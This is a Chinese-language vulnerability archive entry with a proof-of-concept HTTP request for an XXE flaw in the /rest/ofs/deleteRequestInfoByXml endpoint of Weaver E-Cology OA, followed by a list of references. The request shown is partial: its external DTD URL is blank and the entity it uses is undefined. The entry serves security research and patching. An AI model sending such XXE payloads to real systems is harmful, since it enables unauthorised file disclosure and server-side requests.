---
title: 泛微OA E-Cology /rest/ofs/deleteRequestInfoByXml XML 外部实体注入漏洞
cve: ''
severity: 高危
type: XML外部实体注入
vendor: 泛微
product: 泛微OA E-Cology
published: '2026-01-23'
poc: Public
language: http
source: https://gobysec.net/updates#Fanwei
biupoc_url: https://poc.biu.life/ti/5qnhki8lh2nDO1O7OYaKGCx5nymy6hprpI5HU_Pn7pFzbeloldwclm1yGoxdXftqennsCmfefOIUcxRfqL__v4iSpHB537Ik9-3lagQDMGcT53jtMp2HoHqf9-PWwh6whBZ4DTzeCTSBKQ
references:
- https://github.com/dontian122/POC/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Cology%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3deleteRequestInfoByXml%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/643708947
- https://github.com/Asura88/deleteUserRequestInfoByXml
- https://www.cnblogs.com/pursue-security/p/17677321.html
- https://www.h3c.com/cn/d_202309/1931106_30003_0.htm
- http://www.gzwangan.com/?p=3302
- https://ddpoc.com/DVB-2024-7797.html
- https://bbs.chaitin.cn/topic/638
- https://cn-sec.com/archives/1874193.html
- https://www.cnblogs.com/uein/p/17604841.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Cology%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3deleteRequestInfoByXml%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/e-cology-ReceiveTodoRequestByXml-xmlToMap-XXE.html
---

# 泛微OA E-Cology /rest/ofs/deleteRequestInfoByXml XML 外部实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5qnhki8lh2nDO1O7OYaKGCx5nymy6hprpI5HU_Pn7pFzbeloldwclm1yGoxdXftqennsCmfefOIUcxRfqL__v4iSpHB537Ik9-3lagQDMGcT53jtMp2HoHqf9-PWwh6whBZ4DTzeCTSBKQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML外部实体注入
- **影响产品**：泛微OA E-Cology
- **收录日期**：2026-01-23
- **PoC 状态**：Public

## 描述

泛微e-cology是一款由泛微网络科技开发的协同管理平台，支持人力资源、财务、行政等多功能管理和移动办公。泛微e-cology系统接口&nbsp;/rest/ofs/deleteRequestInfoByXml 存在XXE漏洞

## PoC

```http
POST /rest/ofs/deleteRequestInfoByXml HTTP/1.1
Host: 
Content-Type: application/xml
Content-Length: 133
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.2064.126 Safari/537.36
Connection: close
Accept-Encoding: gzip

<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE syscode SYSTEM "http://">
<M><syscode>&send;</syscode></M>
```

独立文件：[`pocs/2026/2026_泛微oa-e-cology-rest-ofs-deleterequestinfobyxml-xml-外部实体注入漏洞.http`](../../pocs/2026/2026_泛微oa-e-cology-rest-ofs-deleterequestinfobyxml-xml-外部实体注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Fanwei
- https://github.com/dontian122/POC/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Cology%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3deleteRequestInfoByXml%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/643708947
- https://github.com/Asura88/deleteUserRequestInfoByXml
- https://www.cnblogs.com/pursue-security/p/17677321.html
- https://www.h3c.com/cn/d_202309/1931106_30003_0.htm
- http://www.gzwangan.com/?p=3302
- https://ddpoc.com/DVB-2024-7797.html
- https://bbs.chaitin.cn/topic/638
- https://cn-sec.com/archives/1874193.html
- https://www.cnblogs.com/uein/p/17604841.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Cology%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3deleteRequestInfoByXml%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/e-cology-ReceiveTodoRequestByXml-xmlToMap-XXE.html
